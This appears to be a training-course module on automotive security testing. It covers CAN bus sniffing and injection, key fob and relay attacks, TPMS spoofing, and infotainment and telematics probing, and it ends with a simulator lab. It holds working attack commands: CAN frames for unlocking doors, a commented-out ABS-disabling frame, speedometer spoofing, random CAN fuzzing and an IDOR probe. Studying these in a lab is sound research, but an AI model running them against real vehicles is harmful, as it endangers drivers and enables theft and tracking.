# Automotive IoT Security Testing

## Learning Objectives
- Understand modern vehicle network architectures and protocols
- Interact with CAN bus, OBD-II, and automotive Ethernet
- Attack vehicle telematics, infotainment, and V2X systems
- Exploit keyless entry, tire pressure, and remote start systems
- Perform responsible automotive security research

## 1. Automotive IoT Architecture

### 1.1 Vehicle Network Overview
```
Modern Vehicle Network Architecture:
┌─────────────────────────────────────────────────────────┐
│                    Vehicle Networks                       │
│                                                           │
│  ┌─────────────┐  ┌──────────────┐  ┌────────────────┐ │
│  │ Powertrain  │  │  Chassis &   │  │  Infotainment  │ │
│  │ CAN Bus     │  │  Safety CAN  │  │  & Telematics  │ │
│  │ (500kbps)   │  │  (500kbps)   │  │  (Ethernet/CAN)│ │
│  │             │  │              │  │                │ │
│  │ - ECU       │  │ - ABS        │  │ - Head Unit    │ │
│  │ - TCU       │  │ - Airbags    │  │ - Navigation   │ │
│  │ - Fuel Inj. │  │ - ESP        │  │ - Bluetooth    │ │
│  │ - Exhaust   │  │ - Steering   │  │ - WiFi/4G/5G   │ │
│  └──────┬──────┘  └──────┬───────┘  └───────┬────────┘ │
│         │                │                    │          │
│         └────────┬───────┴────────────┬──────┘          │
│                  │                    │                   │
│           ┌──────┴──────┐    ┌───────┴────────┐         │
│           │  Gateway    │    │  OBD-II Port   │         │
│           │  ECU        │    │  (Diagnostic)  │         │
│           └─────────────┘    └────────────────┘         │
│                                                           │
│  External Attack Surface:                                │
│  - OBD-II port (physical)    - V2X (802.11p/C-V2X)     │
│  - Bluetooth/BLE             - Cellular (4G/5G)          │
│  - WiFi hotspot              - USB/SD card               │
│  - Key fob (RF 315/433MHz)   - TPMS (315/433MHz)       │
│  - Charging port (EV)        - GPS                       │
└─────────────────────────────────────────────────────────┘
```

### 1.2 CAN Bus Protocol
```
CAN Frame Structure:
┌─────┬────┬─────┬─────┬──────────────┬─────┬─────┬─────┐
│ SOF │ ID │ RTR │ DLC │   Data       │ CRC │ ACK │ EOF │
│ 1b  │11b │ 1b  │ 4b  │  0-8 bytes   │ 15b │ 2b  │ 7b  │
└─────┴────┴─────┴─────┴──────────────┴─────┴─────┴─────┘

Key Properties:
- NO authentication (any node can send any message)
- NO encryption (all messages are plaintext)
- Priority-based arbitration (lower ID = higher priority)
- Broadcast medium (all nodes see all messages)
- Standard (11-bit ID) and Extended (29-bit ID) formats
- Typical speeds: 125kbps, 250kbps, 500kbps, 1Mbps
```

## 2. CAN Bus Hacking

### 2.1 Hardware Setup
```bash
# CAN Bus interface options:
# 1. USB-to-CAN adapters: CANable, PEAK PCAN-USB, Kvaser Leaf
# 2. Raspberry Pi + MCP2515 CAN controller
# 3. Arduino + MCP2515 shield
# 4. OBD-II to CAN adapter (ELM327 for basic, SocketCAN for advanced)

# Linux SocketCAN setup
sudo apt install can-utils

# Configure CAN interface (USB adapter)
sudo ip link set can0 type can bitrate 500000
sudo ip link set can0 up

# Or for virtual CAN (testing without hardware)
sudo modprobe vcan
sudo ip link add dev vcan0 type vcan
sudo ip link set vcan0 up

# Verify interface
ip link show can0
candump can0  # Start listening
```

### 2.2 CAN Bus Sniffing and Analysis
```bash
# Dump all CAN traffic
candump can0 -t z  # With timestamps

# Log to file for analysis
candump -l can0    # Creates candump-YYYY-MM-DD.log

# Filter specific CAN IDs
candump can0,7DF:7FF  # OBD-II requests only

# Using cansniffer for real-time analysis
cansniffer can0
# Shows: changing bytes highlighted, static bytes dimmed
# Great for identifying which ID corresponds to which action

# Analyze with SavvyCAN (GUI)
# Download from: https://github.com/collin80/SavvyCAN
# Load candump logs for visual analysis

# Python-based CAN analysis
python3 -c "
import can
bus = can.interface.Bus(channel='can0', bustype='socketcan')
for msg in bus:
    print(f'ID: {msg.arbitration_id:03X}  Data: {msg.data.hex()}  DLC: {msg.dlc}')
"
```

### 2.3 CAN Bus Injection
```bash
# Send a single CAN frame
cansend can0 7DF#0201050000000000  # OBD-II: Request coolant temp

# Replay captured traffic
canplayer -I candump-log.log can0

# Fuzzing CAN IDs
# WARNING: Can cause unexpected vehicle behavior!
# Only on bench setup or with safety precautions!
cangen can0 -g 10 -I r -D r -L 8  # Random CAN frames

# Targeted injection examples (vehicle-specific):
# Unlock doors (example - varies by make/model)
cansend can0 2A0#0000000100000000

# Disable ABS (example - DANGEROUS)
# cansend can0 1A0#0000000000000000

# Spoof speedometer
for speed in $(seq 0 10 200); do
  hex=$(printf '%02X' $speed)
  cansend can0 3B0#00${hex}000000000000
  sleep 0.1
done
```

### 2.4 CAN Bus Reverse Engineering
```python
#!/usr/bin/env python3
"""Reverse engineer CAN bus messages by correlating with physical actions"""

import can
import time
from collections import defaultdict

class CANReverseEngineer:
    def __init__(self, channel='can0'):
        self.bus = can.interface.Bus(channel=channel, bustype='socketcan')
        self.baseline = defaultdict(list)
        self.action_data = defaultdict(list)

    def capture_baseline(self, duration=10):
        """Capture normal idle traffic"""
        print(f"[*] Capturing baseline for {duration}s (don't touch anything)...")
        end_time = time.time() + duration
        while time.time() < end_time:
            msg = self.bus.recv(timeout=1)
            if msg:
                self.baseline[msg.arbitration_id].append(msg.data.hex())

        print(f"[*] Baseline: {len(self.baseline)} unique CAN IDs")

    def capture_action(self, action_name, duration=10):
        """Capture traffic during specific action"""
        print(f"[*] Perform action: '{action_name}' NOW! Capturing for {duration}s...")
        end_time = time.time() + duration
        while time.time() < end_time:
            msg = self.bus.recv(timeout=1)
            if msg:
                self.action_data[msg.arbitration_id].append(msg.data.hex())

    def diff_analysis(self):
        """Find CAN IDs that changed during the action"""
        print("\n[*] Differential Analysis Results:")
        for can_id in self.action_data:
            baseline_values = set(self.baseline.get(can_id, []))
            action_values = set(self.action_data[can_id])
            new_values = action_values - baseline_values

            if new_values:
                print(f"\n  CAN ID 0x{can_id:03X}:")
                print(f"    Baseline values: {list(baseline_values)[:3]}")
                print(f"    New values:      {list(new_values)[:5]}")

            # Check for new CAN IDs
            if can_id not in self.baseline:
                print(f"\n  NEW CAN ID 0x{can_id:03X} (not in baseline):")
                print(f"    Values: {list(action_values)[:5]}")

# Usage
re = CANReverseEngineer()
re.capture_baseline(duration=10)
input("\n[*] Press Enter, then perform the action (e.g., press brake pedal)...")
re.capture_action("brake_pedal", duration=5)
re.diff_analysis()
```

## 3. Key Fob and Keyless Entry Attacks

### 3.1 Key Fob Signal Analysis
```bash
# Key fobs typically use 315MHz (US) or 433MHz (EU)
# Most modern cars use rolling codes (KeeLoq, AUT64, Hitag2)

# Capture key fob signal with HackRF
hackrf_transfer -r keyfob_capture.raw -f 315000000 -s 2000000 -g 40

# Analyze with inspectrum or URH
inspectrum keyfob_capture.raw

# Using Flipper Zero for quick capture/analysis
# Sub-GHz > Read > Capture

# Using RTL-SDR + rtl_433
rtl_433 -f 315M -R 0 -S all  # Capture all signals at 315MHz
```

### 3.2 Relay Attack on Keyless Entry
```
Relay Attack (Keyless Entry):
┌──────┐  ~1-5m  ┌──────────┐  ~50-100m  ┌──────────┐  ~1-5m  ┌──────┐
│ Car  │<------->│ Relay    │<----------->│ Relay    │<------->│ Key  │
│      │  LF/RF  │ Device 1 │  Bluetooth/ │ Device 2 │  LF/RF  │ Fob  │
└──────┘ 125kHz  └──────────┘   WiFi      └──────────┘ 125kHz  └──────┘
  Near car         Near car                  Near owner    Near owner

The car thinks the key fob is nearby.
The key fob thinks it's near the car.
Both are fooled - car unlocks and starts!

Tools needed:
- 2x Software Defined Radios (HackRF)
- Or purpose-built relay devices
- Low-frequency (125kHz) and high-frequency (315/433MHz) capability
- Communication link between relays (Bluetooth, WiFi, 4G)
```

### 3.3 TPMS (Tire Pressure Monitoring) Attacks
```bash
# TPMS sensors broadcast on 315MHz (US) or 433MHz (EU)
# Signals are NOT encrypted and include unique sensor IDs

# Capture TPMS signals
rtl_433 -f 315M -R 56  # Decode TPMS signals

# TPMS data includes:
# - Sensor ID (unique per tire, linked to VIN)
# - Tire pressure
# - Temperature
# - Battery status

# Attacks:
# 1. Vehicle tracking via TPMS sensor IDs
# 2. Spoofing low pressure to trigger warnings
# 3. Causing driver distraction with false alerts

# Spoof TPMS signal (requires TX capability)
# Generate fake low-pressure alert
# This can distract drivers or cause them to pull over
```

## 4. Infotainment and Telematics

### 4.1 Infotainment System Testing
```bash
# Modern infotainment runs Android Auto, QNX, or Linux
# Attack surfaces: WiFi, Bluetooth, USB, OBD-II gateway

# Bluetooth attack on infotainment
hcitool scan  # Find car's Bluetooth
sdptool browse <CAR_BT_MAC>  # Enumerate services

# WiFi hotspot attack
# Many cars offer WiFi hotspot - scan for default passwords
airmon-ng start wlan0
airodump-ng wlan0mon  # Find car WiFi SSID

# USB attack
# Craft malicious media files for infotainment
# - Modified MP3 with metadata buffer overflow
# - USB firmware update files
# - Malicious navigation map files

# OBD-II dongle as attack vector
# Many aftermarket OBD-II dongles have WiFi/BLE with weak security
nmap -sV 192.168.0.10  # Scan OBD-II dongle
```

### 4.2 Telematics Unit (TCU) Security
```bash
# TCU provides cellular connectivity for:
# - Remote start/lock
# - Vehicle tracking
# - OTA updates
# - Emergency calls (eCall)

# Cellular modem enumeration
# If you have physical access to TCU:
# - Extract SIM card for cloning research
# - UART/JTAG debug interfaces
# - Firmware extraction

# Remote telematics API testing
# Many vehicle companion apps use REST APIs
# Apply IoT API testing methodology from Module 08:
# - Authentication bypass
# - BOLA/IDOR (access other vehicles)
# - Command injection
# - Unauthorized remote control

# Example: Test vehicle API for IDOR
curl "https://api.vendor.com/v1/vehicles/VIN_NUMBER/doors/unlock" \
  -H "Authorization: Bearer USER_TOKEN"
# Try other VINs to test vehicle isolation
```

## 5. Hands-On Lab: Automotive Security

### Lab Setup
```bash
# ICSim - Instrument Cluster Simulator (CAN bus practice)
git clone https://github.com/zombieCraig/ICSim.git
cd ICSim
make

# Start virtual CAN
sudo modprobe vcan
sudo ip link add dev vcan0 type vcan
sudo ip link set vcan0 up

# Run simulator
./icsim vcan0 &
./controls vcan0 &

# Now practice CAN sniffing, replay, and injection
candump vcan0
cansniffer vcan0
```

### Exercise Checklist
1. Set up virtual CAN bus environment with ICSim
2. Capture CAN traffic during door lock/unlock actions
3. Reverse engineer which CAN ID controls the doors
4. Replay captured messages to lock/unlock doors
5. Fuzz CAN IDs to discover hidden functions
6. Analyze key fob signals at 315/433 MHz
7. Build a CAN bus fuzzer targeting specific ECU
8. Document all discovered CAN IDs and their functions

## Summary
- CAN bus has NO authentication or encryption by default
- Any node on the bus can send any message (spoofing is trivial)
- Key fob attacks (relay, RollJam) enable physical vehicle access
- Infotainment systems bridge external networks to internal CAN
- TPMS enables vehicle tracking and driver distraction attacks
- Telematics APIs may allow remote vehicle control via IDOR
- Always use bench setups or virtual CAN for safety

---
*Next: [Medical Device Security](medical-device-security.md)*
